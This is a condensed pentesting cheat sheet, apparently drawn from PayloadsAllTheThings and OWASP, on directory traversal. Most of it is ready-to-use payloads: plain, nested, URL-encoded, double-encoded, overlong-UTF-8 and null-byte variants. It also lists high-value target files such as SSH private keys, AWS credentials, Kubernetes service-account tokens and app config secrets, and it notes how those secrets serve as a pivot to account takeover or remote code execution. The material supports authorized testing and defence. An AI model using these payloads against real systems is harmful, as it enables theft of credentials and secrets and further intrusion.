# PayloadsAllTheThings / OWASP - Directory Traversal payloads, encodings, interesting files
Sources: https://swisskyrepo.github.io/PayloadsAllTheThings/Directory%20Traversal/ ; https://owasp.org/www-community/attacks/Path_Traversal
Scraped: 2026-11-29 (reference distilled)

## Traversal sequences + encoding bypasses (ladder)
- Plain: `../`, `..\` (Windows), deep: `../../../../../../etc/passwd`.
- Absolute path: `/etc/passwd`, `C:\windows\win.ini`.
- Nested / non-recursive-strip: `....//`, `....\/`, `..../\`, `.../.../` (collapses to `../` after one strip).
- URL-encode: `%2e%2e%2f` (`../`), `%2e%2e/`, `..%2f`, `%2e%2e%5c` (`..\`).
- Double URL-encode: `%252e%252e%252f` (server decodes twice).
- 16-bit/overlong UTF-8 (IIS/old): `..%c0%af`, `..%c1%9c`, `..%ef%bc%8f`, `%c0%ae%c0%ae/`.
- Null byte (PHP<5.3.4 / some langs): `../../etc/passwd%00`, `...%00.png` (terminate before a forced extension).
- Trailing/leading tricks: `/etc/passwd%00`, `....//....//`, `..%00/`, `..%0d/`, `..%ff/`.
- Dot-truncation / long-path (Windows): append many `/./././` or `.` to defeat suffix checks.

## Interesting files to prove impact (minimal, high-signal)
- Linux: `/etc/passwd` (users), `/etc/hosts`, `/proc/self/environ`, `/proc/self/cmdline`, `/proc/self/cwd/<app>`, `/proc/net/tcp`, `~/.ssh/id_rsa`, `~/.bash_history`, app config: `.env`, `config.php`, `wp-config.php`, `settings.py`, `application.properties`, `/var/www/.../database.yml`, framework signing secrets (`secrets.yml`, `secret_key_base`).
- Windows: `C:\windows\win.ini`, `C:\windows\system32\drivers\etc\hosts`, `C:\inetpub\wwwroot\web.config`, `C:\Users\<u>\...`, `\boot.ini`.
- Cloud/container: `/proc/self/environ` (env secrets), AWS creds `~/.aws/credentials`, k8s `/var/run/secrets/kubernetes.io/serviceaccount/token`.

## Prove-and-stop guidance
Read ONE non-sensitive marker file (`/etc/passwd`, `win.ini`) to confirm, then read the app's OWN config secret to show real impact; don't exfiltrate user data. On an app, the config secret (framework key, DB creds) is the pivot to ATO/RCE (cross-ref insecure-deserialization: secret_key_base -> cookie RCE).

## Lesson / pattern
Match the encoding to WHERE the filter sits: app-layer strip -> URL/double-encode; one-pass strip -> nested `....//`; suffix check -> null byte or long-path; base-prefix check -> prepend the base dir. A canonicalize-and-verify-prefix defense beats all of these; a blacklist does not.
